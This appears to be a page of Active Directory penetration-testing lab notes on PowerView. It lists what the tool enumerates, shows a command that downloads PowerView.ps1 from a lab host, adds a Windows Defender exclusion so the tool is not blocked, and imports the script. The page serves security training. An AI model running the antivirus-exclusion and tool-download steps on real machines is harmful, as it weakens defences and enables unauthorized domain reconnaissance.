---
description: >-
  Active Directory security notes for PowerView, covering enumeration, Kerberos, credentials, ACL abuse, lateral movement, exploitation workflow, and validation steps.
icon: magnifying-glass
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---

# PowerView

{% embed url="https://github.com/PowerShellMafia/PowerSploit" %}

### Purpose of PowerView

**PowerView** is a PowerShell module used for Active Directory enumeration.

In particular, it allows you to retrieve information on:

* domain users;
* groups;
* les ordinateurs ;
* les sessions actives ;
* network shares;
* les GPO ;
* les ACL ;
* domain controllers;
* forest and domain relationships.

In this lab:

* on `WS01`, we use **PowerView**;
* on `WS02`, we instead use native PowerShell commands or the Active Directory module.

### PowerView Recovery

We retrieve the following script from the **PowerSploit** project:

```bash
PowerSploit/Recon/PowerView.ps1
```

From the Windows machine, you can download it with:

```powershell
iwr -uri "http://172.16.0.2:8000/PowerView.ps1" -OutFile "PowerView.ps1"
```

### Problem with Windows Defender

By default, **Windows Defender** can block `PowerView.ps1`, as it is often detected as an offensive tool.

In a lab environment, you can add the current folder as an exclusion.

To run in PowerShell administrator:

```powershell
Add-MpPreference -ExclusionPath (Get-Location).Path
```

Then, we import PowerView:

```powershell
. .\PowerView.ps1
```

The dot followed by a space loads the script functions into the current PowerShell session.

<figure><img src="../../.gitbook/assets/image (3195).png" alt=""><figcaption></figcaption></figure>
